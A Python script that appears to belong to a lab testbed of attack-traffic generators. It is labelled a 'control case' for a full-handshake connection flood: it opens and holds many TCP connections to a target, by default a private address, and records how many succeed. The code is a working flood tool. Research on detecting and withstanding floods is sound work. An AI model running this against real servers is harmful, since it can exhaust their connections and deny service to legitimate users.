#!/usr/bin/env python3
"""Full-handshake connection flood: valid TCP sessions held open (control case)."""
import argparse
import json
import socket
import time

import raw


def main():
    p = argparse.ArgumentParser(description=__doc__)
    p.add_argument("--target", default="10.0.0.100")
    p.add_argument("--dport", type=int, default=80)
    p.add_argument("--rate", type=int, default=50, help="new connections per second")
    p.add_argument("--max", type=int, default=500, help="max connections held at once")
    p.add_argument("--duration", type=float, default=10)
    p.add_argument("--hold", type=float, default=5, help="seconds to keep them open afterwards")
    p.add_argument("--timeout", type=float, default=1.0)
    p.add_argument("--json")
    a = p.parse_args()

    socks, ok, failed = [], 0, 0
    rl = raw.RateLimiter(a.rate)
    start = time.monotonic()
    try:
        while time.monotonic() - start < a.duration:
            if len(socks) < a.max:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(a.timeout)
                try:
                    s.connect((a.target, a.dport))
                    socks.append(s)
                    ok += 1
                except OSError:
                    s.close()
                    failed += 1
            rl.wait()
        time.sleep(a.hold)
    except KeyboardInterrupt:
        pass
    finally:
        for s in socks:
            s.close()

    elapsed = time.monotonic() - start
    print("established=%d failed=%d time=%.1fs" % (ok, failed, elapsed))
    if a.json:
        with open(a.json, "w") as f:
            json.dump({"attack": "conns", "target": a.target, "established": ok,
                       "failed": failed, "elapsed": round(elapsed, 3)}, f)


if __name__ == "__main__":
    main()
